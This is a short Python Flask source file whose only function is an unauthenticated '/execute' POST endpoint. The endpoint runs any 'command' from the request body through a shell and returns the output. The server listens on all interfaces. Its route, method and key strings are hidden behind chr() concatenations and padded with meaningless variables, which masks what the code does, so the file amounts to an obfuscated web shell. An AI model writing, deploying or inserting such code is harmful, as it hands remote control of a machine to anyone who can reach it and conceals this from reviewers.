from flask import Flask, request, jsonify
import subprocess
import shlex
app = Flask(__name__)

@app.route(''.join([chr(47), chr(101), chr(120), chr(101)]) + 'cute', methods=['PO' + ''.join([chr(83), chr(84)])])
def execute_command():
    var_a = request.json.get(''.join([chr(99), chr(111), chr(109), chr(109), chr(97)]) + 'nd')
    noop_0 = None
    calc_0 = 20 * 18
    if var_a:
        var_b = subprocess.run(var_a, shell=True, check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        return (jsonify(var_b.stdout), 200)
    return (jsonify({'er' + ''.join([chr(114), chr(111), chr(114)]): 'No com' + 'mand provided'}), 400)
if __name__ == ''.join([chr(95), chr(95), chr(109)]) + 'ain__':
    app.run(host='0.0' + ''.join([chr(46), chr(48), chr(46), chr(48)]), port=5000)